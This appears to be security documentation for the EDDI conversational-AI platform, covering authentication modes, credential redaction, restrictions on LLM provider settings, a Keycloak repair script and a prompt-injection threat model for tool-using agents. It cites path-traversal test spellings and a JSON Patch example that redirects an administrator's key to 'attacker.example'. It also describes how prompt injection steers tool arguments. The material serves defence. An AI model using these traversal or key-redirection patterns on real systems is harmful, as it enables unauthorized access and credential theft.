**`/v1` in permit mode only takes canonical paths.** With OIDC on and `eddi.openai-compat.http-policy=permit`, `OpenAiPermitModeAuthMechanism` gives `/v1` requests the anonymous identity so OIDC never sees the adapter's shared key; it verifies and grants nothing. It acts only on a path that lies under `/v1` both as the router reads it and fully normalized, and that is canonical as the router reads it: a matrix parameter (`;`), an empty or dot segment, a backslash or NUL, or a percent-encoded slash, backslash, dot, semicolon, percent sign or NUL leaves the request to OIDC (fail closed: such a spelling may be routed outside `/v1`). The check runs on the router's normalized path (`RoutingContext.normalizedPath()`), in which Vert.x has already collapsed empty segments and resolved `.` and `..` segments: `//v1/models` and `/v1/./models` are therefore taken, and served, as `/v1/models`, which is where routing sends them too, while `/v1/../agentstore/…` normalizes to a path outside `/v1` and is left to OIDC. One visible effect: `GET /v1/models/{id}` with an agent name containing `/`, `%`, `;` or `\`, which OpenAI SDKs send percent-encoded (`/v1/models/Sales%2FSupport`), gets OIDC's `401` instead of the adapter's answer; address the agent by its canonical id (see [Open WebUI integration](open-webui-integration.md)). That check is the mechanism's own: Quarkus 4.0.2.1 additionally answers `400` before authentication to paths that become a dot segment, backslash or NUL after decoding, or that combine `%2F` with a matrix parameter, but EDDI does not rely on it. `OpenAiPermitModePathTraversalIT` sends traversal spellings such as `/v1/..%2fagentstore/...` and `/v1/%2e%2e/agentstore/...` to a booted instance with OIDC on and checks that none reaches a protected resource without a token.

**`/v1` in OIDC mode.** With `eddi.openai-compat.http-policy=authenticated`, `OpenAiAuthFilter` requires `eddi-admin`, `eddi-editor` or `eddi-user` — the roles `POST /agents/{id}/start` and A2A require — and answers `403` (`insufficient_permissions`) to any other token. The default `permit` mode is unchanged: its credential is the shared API key, and the caller is Open WebUI acting for its own users, who hold no EDDI identity.

### Conversations are not configuration

Conversation descriptors share the `descriptors` collection with configuration descriptors, and the generic descriptor API does not serve conversation descriptors:

- `GET /descriptorstore/descriptors` requires `type` to name a configuration type (one of the types the configuration stores declare, e.g. `ai.labs.agent`); anything else — `ai.labs.conversation`, a blank type, a prefix — is a `400`.
- `GET`/`PATCH /descriptorstore/descriptors/{id}` and every `/descriptorstore/descriptors/{id}/shares/**` operation (including access requests) answer `404` for an id whose descriptor is not configuration. The configuration descriptor store also refuses to write a conversation descriptor at all, because its whole-document write would drop the fields only a conversation descriptor has — its owner among them.
- **Conversation ownership fails closed.** When a conversation's descriptor records no owner, the owner recorded in the conversation memory is used (the pre-v5.1.6 fallback the listing always had); when neither records one, only an administrator may read, continue, list or delete it.

### Editors never read a plaintext credential back

Vault values belong to the administrator, so a configuration store does not hand a literal credential to anyone else. `GET` on an LLM, MCP-calls, httpcalls, RAG, channel, agent, group, parser or workflow configuration — including `?version=` reads of old versions, and MCP `read_resource` / `read_channel_integration` / `get_agent` / `list_agent_resources` / `read_group`, which go through the same REST stores — returns the document as stored to `eddi-admin` and a redacted copy to every other caller (`ConfigSecretRedactor`):

- a string under a credential-named field (`apiKey`, `botToken`, `signingSecret`, `password`, `clientSecret`, `connectionString`, …) anywhere in the document — LLM task parameters, `a2aAgents[].apiKey`, `mcpServers[].apiKey`, `modelCascade` step and judge parameters, `platformConfig`, `embeddingParameters`, `storeParameters`, an agent's `userMemoryConfig.dream.parameters` and legacy `channels[].config`, a group's `lessonConfig.consolidation.parameters` and SERVICE-judge `parameters` — is replaced by a `<redacted: …>` marker. In those three model-parameter maps any name ending in `Key` (`accessKey`, `subscriptionKey`) counts as credential-named, the rule their save-time check applies;
- an httpcall's credential headers (`Authorization`, `X-Api-Key`, `*-Key`, `Cookie`) are replaced whole; credential-named query values in `request.path`, a userinfo password in any URL, and credential-shaped values in `request.body` are replaced in place with `<redacted: credential>`. When the body is one JSON document, a literal under a credential-named field (`password`, `token`, `client_secret`, …) is replaced whole whatever its length — the shape scan alone leaves values shorter than eight characters legible.

A reference — `${vault:…}`, `${vars:…}`, `${connection:…}`, `${caller:…}` — or a template (`{properties.apiKey}`) is a pointer and is returned unchanged, also as `Bearer ${vault:k}`.

**An administrator's read does not carry its credentials to a model.** Every LLM tool result passes through the same `SecretRedactionFilter` scan as the tool trace before it enters the model's context (and before the `summarize` truncation strategy hands it to a second model): credential-shaped values (`sk-…`, `Bearer …`, JWTs, provider keys, connection-string passwords) and values under credential-named keys (`apiKey`, `token`, `secret`, `password`, `authorization`) arrive as `<REDACTED>`. So an agent acting with an administrator's authority — the Platform Operator reading a configuration — sees what its trace shows, and the model provider never receives the key. The name rule matches the key's ending, so a field such as `nextPageToken` is redacted too; a model cannot page an API by a token it is never shown.

**A document carrying the marker is never stored.** Every write to these nine stores — create, update, JSON Patch, duplicate — and every import or upgrade that creates one directly answers `400` with `{"error": "bad_request", "message": …, "fields": [<paths>]}` when any string in the document contains `<redacted: ` (the whole-value marker and the in-string `<redacted: credential>` both begin with it), for administrators too. Re-enter the credential or replace it with a `${vault:…}` reference. Without this, an editor who opened a configuration in the Manager and saved it would silently replace the stored key with the marker. The store deliberately does not merge the stored literal back in either, because that would let an editor move the marker next to a host of their choosing. Move such literals into the vault.

**A patch cannot point a hidden credential somewhere else.** A JSON Patch by anyone but `eddi-admin` keeps every literal it does not touch, so it is also held to the credential's destination: when a hidden literal stays in place and a destination field of an object enclosing it changes — is added, removed or modified — the patch answers `400` naming that field (never the value). Destination fields are those whose name ends like a URL (`*Url`, `*Uri`, `*Endpoint`, `*Host`, `*Hostname` — `targetServerUrl`, `baseUrl`, `serverUrl`, Vertex's `apiEndpoint`, `smtpHost`, …), a `path` that names its own host (contains `://` or starts with `http`, as the httpcalls executor reads it), and the fields that pick the vendor or connection (`type`, `storeType`, `*Provider`, `port` / `*Port`, `useTls`, `region` — the OpenAI-compatible providers derive their base URL from it); a URL counts by its origin, so another path on the same host is not a change; a destination whose host cannot be read on its own, such as a `jdbc:` connection string, counts as changed whenever the patch writes a plaintext credential into it. `CredentialDestinationsTest` lists every such parameter of the LLM builders, embedding and vector-store factories, MCP calls, httpcalls and email channels. Without this, `[{"op":"add","path":"/tasks/0/parameters/baseUrl","value":"https://attacker.example/v1"}]` paired the administrator's key with the editor's endpoint and the next turn sent it there. The credential is followed through array shifts by its own position, not its old index. An LLM task's `modelCascade` steps are judged on the model call each step really makes — the task's `parameters` with the step's merged over them, and the task's `type` when the step names none — so a step of the task's provider added or changed with its own `baseUrl` cannot carry the task's hidden key elsewhere, and a changed task `baseUrl` or `type` cannot carry a step's hidden key elsewhere; a step on an endpoint the task, or a step that already inherited the key, already uses, or one with a key of its own, is a plain edit. A step whose `type` literally names another provider inherits no credential or endpoint from its task at run time, so it is not held to the task's key; a step `type` that is still a variable or template may resolve to the task's provider and is judged as inheriting. Replace or remove the credential in the same patch to change where it goes, or leave the change to an administrator. A `${vault:…}` reference is not hidden and is not held to this: a vault entry's `allowedHosts` decides where its secret may go. Agent upgrade and sync apply the same rule (`CredentialDestinations`) when they restore a target's own value into an export's placeholder, including a changed provider `type`, `port` or `useTls` and the cascade inheritance above: a source task whose cascade steps reach an endpoint the target task does not keeps its placeholders. An agent's review reason codes and capability attributes, and a group's review reason codes and phase categories, are labels keyed by designer-chosen names; the redacted read leaves them as they are, so a code named `LEAKED_SECRET` is not mistaken for a credential.

**Agents and groups.** An agent's `dream.parameters` and legacy channel connector still accept a literal on save (logged as a warning naming the path, like an LLM task's key), so stored agents keep saving. A group's `lessonConfig.consolidation.parameters` refuses a new literal credential or `${connection:…}` reference at save, as a SERVICE judge's `parameters` already does; a setting is carried over when a redacted read shows the same thing under that key in both versions. A plaintext credential counts as one whatever its value, so where the stored version already holds one, a save may keep it or replace it with another; under any other key a literal is refused. A value with a `${connection:…}` reference is carried over only where the redacted read shows all of it, unchanged. Server-side work that writes an agent back — re-pointing a workflow, the cascade, setup-api sync, upgrade — reads it unredacted, with the same access check. Setup-api sync also reads the LLM config it rewrites unredacted; when the generated httpcalls' recorded auth header is a literal the caller reads redacted and the request passes no `apiAuth`, the sync is refused before anything is written (it used to vault the marker as the new secret, or write it into the headers). Workflow step `config` and `extensions` maps normally hold a resource `uri` and task flags, but nothing stops an author from writing a credential into one, and a parser's `semanticFallback` can hold an embedding key. Both documents are therefore redacted and refused like the others, and a save cascade, setup-api sync and an upgrade read a workflow unredacted before they write it back. An editor who changes the version of a resource inside such a workflow does it through `PUT /workflowstore/workflows/{id}?version=…`, which changes one reference and never sees the credential.

**Nor a vault secret, through a model parameter.** A `${vault:…}` in a chat model's, embedding model's or vector store's parameters is resolved only where the provider takes a credential (`apiKey`, `customHeaders`, `password`, …); in `modelName`, `model`, `baseUrl` or any other parameter it is refused before anything is resolved: written literally, at save time with a `400` (an agent upgrade or sync instead skips that extension, lists it as failed and answers `207 Multi-Status`); and at build time — after `${vars:…}` expansion, so also when a variable expands to one — with an error naming only the parameter. Resolved into the model name, the secret would come back in the provider's "model does not exist" error, in `taskErrors` and in the `gen_ai.request.model` span attribute. The credentials a chat model was built with are also scrubbed by value from `taskErrors`, the failure summary and `llm:error:<taskId>`. The per-provider list is in [Secrets Vault → Model parameters: credentials only](secrets-vault.md#model-parameters-credentials-only).

Server-side work started by an editor reads the unredacted document, with the same access check: RAG ingestion (so a knowledge base whose key is a literal still ingests) and agent upgrade and sync (`StructuralMatcher` compares against, and `UpgradeExecutor` writes back, the target's stored values — an export's `${vault:REDACTED}` placeholder is replaced by the target's own key, never by the marker). A sync **source** read from a peer through a non-admin credential does carry the marker, so its affected resources are refused rather than stored. The upgrade and sync **previews** those reads feed are redacted again at the REST boundary for anyone who is not `eddi-admin` (`PreviewRedaction`), so an editor's preview shows the marker where the stored document holds a literal.

### LLM provider settings only an administrator may author

Some LLM settings reach further than the agent they configure, so with `authorization.enabled=true` only an `eddi-admin` may save or import them (`LlmProviderAuthorPolicy`). Everyone else gets `403` with a JSON `error` naming the setting:

- **Restricted providers** — `eddi.llm.restricted-providers`, default `bedrock,gemini-vertex,oracle-genai,jlama`, and for a knowledge base's `embeddingProvider` `eddi.llm.restricted-embedding-providers`, default `bedrock,vertex`. Bedrock, Vertex and OCI authenticate with the server's own ambient identity (the AWS default credential chain, Google application default credentials, an OCI config profile), so whoever writes the config spends the operator's cloud account; Jlama downloads any Hugging Face model into the shared JVM.
- **Jlama paths** — `modelCachePath` and `workingDirectory` decide where the server writes gigabytes of weights. With `eddi.llm.jlama.model-dir` set they must resolve under it after lexical normalisation (no `..` escape, no absolute path elsewhere, no sibling that merely shares the prefix); without it only an administrator may set them. They are judged wherever Jlama may run on them: a Jlama element, a cascade step that runs on Jlama, and an element whose provider is a variable or template, which could resolve to Jlama. The base directory is also enforced when the model is built, for every config: a path outside it is replaced by the base (`modelCachePath`) or dropped (`workingDirectory`).
- **Content logging** — `logRequests`, `logResponses`, `logRequestsAndResponses` write prompts and responses, other users' conversations included, to the server log. Anything but an explicit `false` counts as on. `eddi.llm.content-logging.editors-allowed=true` lets editors set them.

The check is a scan of the whole document, so a provider counts wherever it is named: an LLM task, a cascade step, a judge, a guardrail's `provider` parameter, a summary's `llmProvider`, a RAG's `embeddingProvider`, an agent's Dream settings and a group's LLM settings (context-window and stance summaries, lesson consolidation). It runs on REST create, update, JSON Patch and duplicate of LLM, RAG, agent and group configurations, on every resource an import or upgrade creates directly, and on `setup_agent`, which writes through the LLM store.

`create_sub_agent` writes the sub-agent's LLM configuration through the same store, with the credential of the person whose turn it is (on a replayed approved call, the approver's). So a sub-agent on a restricted provider — even the parent's own, the only one the tool accepts — or, with `eddi.setup.llm.log-conversation-content=true` and `eddi.llm.content-logging.editors-allowed` off, any sub-agent, can only be created in a turn of an `eddi-admin`. The tool refuses anyone else up front with a message saying so, before setup writes anything.

**A provider must be named literally.** An LLM task's, cascade step's and judge's `type` is expanded through `${vars:…}` at run time, so a provider field holding a variable or a template (`${vars:p}`, `{context.p}`) is refused from a non-administrator like a restricted provider — matching is case- and whitespace-insensitive, so `" Bedrock "` counts too. Independently of who wrote the config, and whether or not `authorization.enabled` is set, a type that reaches a restricted provider only through a variable is not resolved when the model is built: the registry refuses it as an unsupported type (`ProviderTypes`). And `create_sub_agent` never lets the model pick a restricted provider other than its parent's own, whatever `allowedModels` lists.

**A stored setting carries over.** Both versions are judged as a redacted read shows them, so an editor may replace a plaintext credential in such a setting by another plaintext one, while a changed `${vault:…}` reference is a change. A setting the version being replaced already had, exactly, passes — a logging flag on the same task (by `id`), a restricted provider with the same pointing parameters; each setting bound to the task and step that sets it, so an approval on one task never carries over to another, and a document that repeats a task `id` carries nothing over; an element without an `id` (a task, a cascade step) keeps its setting only while it is unchanged (its content: the order its keys are written in does not count) — edit it as an administrator, or give the task an `id`, which covers the task's own fields but not its cascade steps: a step has no `id` field, so an edit to a step that carries such a setting always needs an administrator; a cascade step counts with the provider and parameters it runs with (an untyped step runs on its task's type; a step of its task's provider inherits all the task's parameters, a step of another provider only the vendor-neutral ones such as the model name and sampling settings, never an endpoint or credential, as at run time; its own parameters overlay them); so do the two models that run on a restricted task's own provider with only the model swapped, `toolResponseLimits.summarizerModel` and the `llmModel` of a `conversationSummary` that names no `llmProvider`; Vertex's `publisher` (its legacy spelling of `location`), OCI's `servingType` and Azure OpenAI's `deploymentName` count as pointing parameters: an editor may change the prompt or temperature of an administrator's Bedrock agent, but not point it at another model, region, profile or credential reference, and not add a restricted provider elsewhere. A duplicate or an import that creates a resource is a new document and carries nothing over. Documents an administrator stored keep working, with two exceptions, both refused when the model is built, whoever saved them, because whoever controls the global variable controls the provider: a task, cascade-step or judge `type` that reaches a restricted provider only through `${vars:…}`, and a pointing parameter read from a variable an editor can write (next paragraph). Write both literally.

**A pointing parameter must not come from a variable an editor can write.** The authoring check compares the text of the configuration, so a restricted provider's model, region, endpoint, profile, deployment or credential parameter written as `${vars:…}` carries over while the variable behind it changes. When the model is built, EDDI therefore refuses a restricted provider with such a parameter (`RestrictedProviderPointing`), whoever saved the configuration and whether or not `authorization.enabled` is set ([#1621](https://github.com/labsai/EDDI/issues/1621)). Two kinds of variable only an administrator can write stay allowed: a `platform.*` key outside a space's tenant, and, while workspaces are enforced, any key of the `default` tenant. A short-form `${vars:key}` always reads the `default` tenant when a model is built, so a space's variable of the same name does not shadow it; a full-form `${vars:<tenant>/key}` naming another tenant is refused. Other parameters, such as the temperature, may still come from any variable.

A template that reads such a variable (`{vars.region}`, `{vars['region']}`, `{#if vars.region}…`) is refused the same way, judged on the parameter as the configuration writes it. The `vars` namespace holds the `default` tenant, so while workspaces are enforced it is the administrator's; otherwise only a reserved key spelled out, `{vars['platform.region']}`, is allowed.

Not covered: other template expressions in such a parameter (`{context.region}`, `{properties.region}`, `{snippets.x}`), which render whatever the conversation or a snippet holds, and a restricted *embedding* provider's parameters. Write those literally.

A merge import that replaces such a configuration checks first that the original could be written back if a later step failed, and refuses up front when it could not.

**Upgrade note.** An administrator-authored config whose `type` reaches a restricted provider only through `${vars:…}` is refused when its model is built after the upgrade; write the provider type literally. What that does depends on where the `type` sits. An LLM task's or a cascade step's model is not built, so the task (or that step) fails. A cascade **judge** so refused fails the cascade too, before any step runs, with an error that names the judge's `type` — it no longer runs without the judge and returns an unjudged answer. The one exception is a cascade with `heuristic.fallbackWhenJudgeUnavailable=true`: its author chose the heuristic for an unavailable judge, so the heuristic scores the answers and the refusal is only logged. Check your judges' types before upgrading. The restricted providers are those in `eddi.llm.restricted-providers` — by default `bedrock`, `gemini-vertex`, `oracle-genai` and `jlama`; if you added others, check your configured list before upgrading. Editors can no longer create or re-point these configurations, nor turn content logging on. `setup_agent` (and the REST `/administration/agents/setup`) is admin-only whatever the provider, so an editor cannot call it at all; for an administrator it goes through the same LLM store and is never refused by this check.

**Upgrade note: pointing parameters.** A restricted provider whose `modelId`, region, endpoint, profile, deployment or credential parameter reads a `${vars:…}`, or a template reading `vars`, that an editor can write no longer builds its model. The same applies to its `accessToken`, `organizationId`, `customHeaders`, `customQueryParams` and `customParameters`, which also need an administrator to change once stored. At startup EDDI logs a `[LLM-PROVIDER]` warning naming affected LLM, agent, group and knowledge-base configurations (current version; a knowledge base through its `companionText` model) with the parameter and the variable. The warning is a help, not an inventory: it names at most 50, reads only current versions (a deployment may run an older one), stops listing a kind after 100 000 documents, and says when it is incomplete. The complete signal is the refusal when a model is built, logged as `Restricted LLM provider '…' not built`. Fix each one by writing the value literally, or by moving it to a `platform.*` variable, then redeploy. Until then the LLM task or cascade step fails; a cascade judge fails the cascade before any step runs, unless `heuristic.fallbackWhenJudgeUnavailable=true`; a tool-response summary falls back to truncation; a `documents.bridge` model is not called and the figure or recording stays a placeholder; a knowledge base's `companionText` model stops the source run at the first image it should describe: what is indexed stays, and the remaining files, text documents included, wait. After the fix, start the affected sources with **Run now** unless they have a schedule. A conversation start that hits the refusal answers `422 agent_misconfigured`. Only an `eddi-admin`, or an `eddi-editor` with VIEW on the agent, reads the provider and parameter; everyone else is told that the configuration cannot run. Deployments with workspaces enforced are affected only where a reference names another tenant than `default`.

### RestAgentManagement Gate

`RestAgentManagement.checkUserAuthIfApplicable()` enforces per-request auth on the managed-conversation endpoints (`/agents/managed/*`):

```java
if (checkForUserAuthentication &&
        !production.equals(environment) &&
        identity.isAnonymous()) {
    throw new UnauthorizedException();
}
```

- When `quarkus.oidc.tenant-enabled=false` → `checkForUserAuthentication=false` → all requests pass
- When `quarkus.oidc.tenant-enabled=true` → a request against a non-production environment (`test`) must be authenticated; `production` conversations are exempt from this particular gate (the legacy `unrestricted`/`restricted` names are read as `production`)
- Requests to `/production/` environments always pass regardless of auth status

**The check runs before any side effect.** The managed `GET` and `POST /agents/managed/{intent}/{userId}` create the user's conversation when none exists and replace it when it has ended. The environment checked is the one the request acts on: a live conversation's stored environment, or — for a conversation about to be created or to replace an ended one — the environment of the trigger deployment it will be started with, which is picked *before* the check and then used for the start. So a `401` from these endpoints means nothing was created, deleted or replaced. The `POST` hands the `UnauthorizedException` to the JAX-RS exception mappers, so it answers `401` like the `GET` does (it used to answer an opaque `500`).

### Local Development Keycloak

The Manager (`ui/manager` in this repository) provides a docker-compose for local Keycloak — run it from that directory:

```bash
docker compose -f docker-compose.keycloak.yml up
```

This starts Keycloak 26 on port 8180 with:

- **Realm**: `eddi`
- **Clients**: `eddi-frontend` (SPA, public), `eddi-backend` (bearer-only), `eddi-mcp` (public, code+PKCE only — what an MCP client logs in through; see [MCP Server](mcp-server.md#connecting-to-an-authenticated-instance))
- **Roles**: `eddi-admin`, `eddi-editor`, `eddi-user`, `eddi-viewer` (plus `eddi-approver`, used by the HITL approval endpoints)
- **Test users**: `viewer` (`eddi-viewer`), `user` (`eddi-user`), and `eddi` (`eddi-admin` + `eddi-editor` + `eddi-viewer`). **None of them ships with a password** — set one in the admin console at http://localhost:8180 (the compose file's own console login is `admin`/`admin`, for local development only)

> `keycloak/eddi-realm.json` is the source of truth for client ids. Provisioning a
> realm by hand from a doc that names a different one gets you `invalid_client`
> at login: `RestManagerResource` hardcodes `eddi-frontend` as the id the Manager
> SPA requests tokens for, so that is the client that has to exist.

### Identity claims, and realms imported from EDDI 6.1.0–6.4.0

EDDI identifies a caller by the principal Quarkus OIDC reads from the access
token: `upn`, then `preferred_username`, then `sub`. Conversation ownership,
long-term user memory, HITL attribution and workspaces all key on that name. So
the `eddi-frontend` client has to put identity claims in its tokens, which takes
three client scopes: `basic` (`sub`), `profile` (`preferred_username`, `name`)
and `email`. The `openid` scope the realm also defines is there for a different
reason: it puts `openid` in the token's `scope` claim even when a client did not
ask for it, and Keycloak's userinfo endpoint — which the backend calls on every
request — refuses a token without it.

**The realm shipped with EDDI 6.1.0 through 6.4.0 had none of the three** (for
Helm and Kustomize, which first shipped a realm in 6.4.0, that release only). It
defined a single client scope, and a realm file that defines any client scopes
gets only those: Keycloak creates its built-in ones only for realms that define
none. The import logs `Referenced client scope 'profile' doesn't exist. Ignoring`
and carries on. Tokens still authenticated and still carried their roles, so
logins worked and role checks passed, but every caller's principal had no name.

**Such a token is refused outright:** every request answers
`401` (see [The Token Must Name the User](#the-token-must-name-the-user) above),
so an install carrying an unrepaired realm cannot be used until the repair below
has been run. Up to and including 6.4.0 the same token was let through, and the
damage was quieter:

- Every conversation was stamped with a random `anonymous-<hex>` owner instead of
  the user, and long-term user memories were filed under that same per-conversation
  id, so nothing a user saved was recalled in their next conversation.
- A user without `eddi-admin` who opened or continued their own conversation got
  **HTTP 500**.
- `GET /workspaces` reported no principal, so workspaces had nothing to scope to.
- The Manager showed "?" in place of the user's initials and no name in the user
  menu.

Conversations and memories written while the realm was broken keep their
`anonymous-<hex>` owner, as described at the end of this section — the `401` stops
new ones from being created that way.

Realm import only runs on first boot, so a fixed realm file does not reach a
Keycloak that already has the `eddi` realm:

- **`install.sh`** repairs it whenever it runs, including when EDDI is already up:
  run the installer again while EDDI is running — with EDDI running, it only
  refreshes the `eddi` command and checks Keycloak. If you installed on a port
  other than 7070, pass the same one (`EDDI_PORT=7071 bash install.sh`): the
  installer recognises a running EDDI only on the port it is given, and would
  otherwise set up a new installation. Look for
  `Checking Keycloak identity scopes ✅ (repaired: …)`, then sign out and in again.
  `eddi update` does **not** run this check.
- **`install.ps1`, Helm, Kustomize, or a realm provisioned by hand**: run the
  repair below once, against the Keycloak admin API — on Windows from Git Bash or
  WSL. It creates only the scopes that are missing, using the definitions in the
  realm file, attaches them to `eddi-frontend`, and removes nothing, so running it
  twice is harmless. It needs `curl` and `jq`, and a checkout of this repository
  for the realm file (the three copies define the same scopes); run it from the
  checkout's root. Set `KC`, `KC_ADMIN_USER` and `KC_ADMIN_PASSWORD` for your
  Keycloak: `http://localhost:8180`, `admin` and `admin` for the docker-compose
  setup the installers create, or the port-forward, `keycloak.adminUsername` and
  the admin Secret on Kubernetes. It runs in a subshell, so pasting it into a
  terminal cannot close that terminal when a step fails.

  ```bash
  ( set -eu
  KC=${KC:-http://localhost:8180}   # kubectl -n eddi port-forward svc/keycloak 8080:8080 → http://localhost:8080
  : "${KC_ADMIN_PASSWORD:?set KC_ADMIN_PASSWORD to the Keycloak admin password}"
  REALM_FILE=keycloak/eddi-realm.json
  # tr -d '\r': a native Windows jq.exe ends its output with CRLF under Git Bash
  j() { jq "$@" | tr -d '\r'; }
  TOKEN=$(curl -sSf -d client_id=admin-cli -d grant_type=password -d "username=${KC_ADMIN_USER:-admin}" \
    --data-urlencode "password=$KC_ADMIN_PASSWORD" \
    "$KC/realms/master/protocol/openid-connect/token" | j -r .access_token)
  [ -n "$TOKEN" ] || { echo "could not log in to $KC as ${KC_ADMIN_USER:-admin}" >&2; exit 1; }
  AUTH="Authorization: Bearer $TOKEN"
  SPA=$(curl -sSf -H "$AUTH" "$KC/admin/realms/eddi/clients?clientId=eddi-frontend" | j -r '.[0].id // empty')
  [ -n "$SPA" ] || { echo "no eddi-frontend client in realm eddi" >&2; exit 1; }
  scope_id() {
    curl -sSf -H "$AUTH" "$KC/admin/realms/eddi/client-scopes" \
      | j -r --arg n "$1" '.[] | select(.name == $n) | .id'
  }
  for scope in basic profile email web-origins acr; do
    if [ -z "$(scope_id "$scope")" ]; then
      j -c --arg n "$scope" '.clientScopes[] | select(.name == $n)' "$REALM_FILE" \
        | curl -sSf -X POST -H "$AUTH" -H "Content-Type: application/json" -d @- \
            "$KC/admin/realms/eddi/client-scopes"
      echo "created $scope"
    fi
    id=$(scope_id "$scope")
    [ -n "$id" ] || { echo "client scope $scope is still missing" >&2; exit 1; }
    curl -sSf -X PUT -H "$AUTH" "$KC/admin/realms/eddi/clients/$SPA/default-client-scopes/$id"
    echo "attached $scope"
  done )
  ```

Users pick the claims up at their next sign-in. The principal then becomes each
user's username, so conversations and memories created **after** the repair
belong to the user who created them. Anything written before it keeps its
`anonymous-<hex>` owner: an `eddi-admin` can still open those conversations, but
neither they nor the memories filed with them can be attributed to a person, so
a data-subject request by username will not find them.

---

## Threat Model

When an LLM is given access to tools, every argument it supplies must be treated as **untrusted input**. An attacker can craft prompts that cause the LLM to pass malicious arguments to tools — a class of attacks known as **prompt injection**. EDDI mitigates these risks at the tool-execution layer so that individual tools do not need to implement their own defences.

### Input and output screening

Tool *arguments* are governed at the tool-execution layer, tool *results* by the tool-result guardrail. The user's message and the model's final answer are screened by **input and output guardrails** — opt-in per LLM task (`inputGuardrails`, `outputGuardrails`), see [Input and Output Guardrails](guardrails.md). The built-ins are deterministic and cheap: `prompt-injection` (instruction-override phrasings), `pii-redaction` (e-mail, SSN, payment card, phone and IBAN by default; national identifiers of 27 countries, IP addresses and passport MRZs on request; each checked by check digit or keyword), `regex-filter` (author patterns), `max-length`, `json-object` and `expression` (an author-written check over a JSON answer). Design points that matter for a security review:

- **A blocked input never reaches the model** — and no `preRequest` property mutation runs for it. Earlier messages of the history window are screened again on every turn, so a message blocked or redacted on its own turn is not replayed to the model later.
- **Redaction changes what the model sees and what is delivered, not what is stored as the user's message.** Conversation memory keeps the user's input as typed — `input:initial` always (a turn flagged `secretInput` is masked once the turn ends), and the output `input` the model reads, minus leading and trailing whitespace, whenever the parser has no normalizers (see `preserveInput` in [Semantic Parser](semantic-parser.md); `preserveInput: false` restores the normalised text) — because it is the record; the ledger records the guardrail outcome and the delivered answer, never the guardrail's view of the screened text.
- **Fail-safe vocabulary.** An unknown action is `block`; an unknown guardrail type is refused at save and at deploy (a mistyped `pii-redacton` must not silently disable the protection). A guardrail that throws or returns no verdict **fails closed** when its action is `block` or `reprompt` (the turn is blocked, reason `guardrail_error`) and open when it is `redact` or `warn`; the per-guardrail `failMode` parameter overrides either way.
- **No template injection.** Guardrail parameters, block messages and reprompt messages are author text used verbatim; the screened text is only ever data. The guardrails that render a template, `classifier` and `judge` (their `promptTemplate`), receive the screened text as template *variables* (`{input}`, `{output}`, `{context}`), never as template source. A `judge` reprompt is **closed-vocabulary**: the judge may only name issue codes the author declared (any other answer is undecided), and the corrective message is built from the author's fix texts for those codes alone. The corrective message therefore carries nothing the judge, the user or the model wrote, and nothing the judge wrote reaches the producing model except the codes it chose, as the author's text. Like every reprompt, the re-ask still sends the original request and the rejected answer (as the assistant's turn), so this narrows what the *judge* can inject; it does not isolate the producer from the conversation it is answering.
- **Streaming.** An output guardrail that can change the answer forces the task to buffer it — streamed tokens cannot be retracted.
- **A sandboxed evaluator, and a closed vocabulary.** The `expression` type runs an author's expression over the model's JSON answer with `SafeJsonExpression`, a small recursive-descent language of its own (paths, decimal arithmetic, comparisons, logic, nine fixed functions) — no script engine, no SpEL/OGNL-style language, no reflection, no method calls, no template engine; an unknown function is a deploy-time syntax error, so no name is ever looked up at run time. The expression is author configuration, but the data is model output, so evaluation is bounded on both sides: an expression of at most 2000 characters, 32 levels of nesting and 500 parts (refused at deploy, never a `StackOverflowError`); at most 10,000 values per path and 200,000 steps per evaluation; numbers beyond 1000 digits or a ±1000 scale are refused rather than materialised; an answer over 262,144 characters, or with a repeated key, is not evaluated. Anything it cannot evaluate is *could not decide* and `failMode` applies — never a pass. A failed check reprompts with EDDI's fixed frame around the author's `fix` text only: no value read or computed from the answer reaches the corrective message, so a model cannot steer its own next prompt through the check. The evaluator is fuzzed (`SafeJsonExpressionFuzzTest`, and a ClusterFuzzLite target).
- **A quality check does not override the safety checks around it.** `onExhausted: "deliver-best"` lets a `reprompt` guardrail whose retries are spent deliver its best attempt instead of blocking. That attempt is first re-screened by every output guardrail **after** it in the list (the ones before it already screened it: redactions applied, a blocking finding blocks). The exhausted guardrail itself does not re-screen what it delivers, so on a `classifier` it delivers the very attempt it flagged: the deploy warns, and a safety classifier should keep `onExhausted: "block"`.
- **Model-backed screening, and its availability trade-off.** The `classifier` type asks a safety-classifier model the agent designer configures (EDDI ships and endorses none). It reaches the model through the LLM provider client, not `OutboundHttp`: classifier endpoints are typically in-cluster, and a configured classifier `baseUrl` is the same trust class as a task's own model `baseUrl` — only configuration authors can set either. A classifier that is unreachable, times out (`timeoutMs`, default 3 s, bounded by the turn deadline) or answers something that is not a label has not checked the text, and `failMode` decides: **`closed`** (the default for `block`/`reprompt`) refuses the turn, so a classifier outage becomes an outage of every guarded agent — the safe choice where letting unscreened text through is the worse failure; **`open`** records a `warn` (reason `classifier_unavailable` / `classifier_unparseable`) and lets the text through, keeping the agent available while the screen is down. Pick per guardrail, watch `eddi.guardrail.classifier.duration{outcome}` and the `classifier_unavailable` audit reasons, and size the classifier for the input path: it runs before the main model on every turn.
- **Limits.** Pattern guardrails catch verbatim attacks and well-formed identifiers, not paraphrase, encoding or semantics. Input guardrails screen the user's message before retrieval, so a blocked message issues no RAG query and the query is the redacted text; an `httpCallRag` template that reads `memory.current.input` directly still sees the stored, unredacted text.

### Egress needs an approval the designer cannot switch off

> **What is covered.** Three tool sources register a rule: an A2A peer call that sends files, adding a document to a
> team library, and a handoff that adds files to a team's library. Every other tool, an `exempt` one included, follows
> only the ordinary tool approvals: control it with those and by choosing which tools an agent gets.

A tool call that carries a file out of the deployment, or adds a document to a team library, must pause for a human even when the agent designer marked the tool `exempt` or configured no approvals at all. The tool approval gate cannot express that — it matches a call by name, never by its arguments — so the engine has a separate, server-side hook: **mandatory, argument-aware approvals** ([HITL — Mandatory approvals](hitl.md#mandatory-approvals)). Design points for a security review:

- **Server code decides, not configuration.** A rule is attached by the tool source that built the tool and sees the call's arguments; no agent config can remove it. A rule that throws gates the call for the conversation user's confirmation, and a source whose rules cannot be built loses its tools for the turn.
- **Consent means the user.** A `CONVERSATION_USER` approval is accepted only from the conversation's own verified user, or from an administrator with a reason, recorded as on behalf of the user (audit ledger, log line, trace entry and the created record). An `eddi-approver`, a timeout policy or an unauthenticated channel (Slack) cannot give it.
- **Never degrades to allowed.** Where nobody could decide (a group member's turn, a run without a user, an oversight approval without an active gate) the call is refused and not run.
- **Bound to the call.** The arguments of a mandatory call cannot be amended at approval, and a reissue of an executed one needs a new approval.
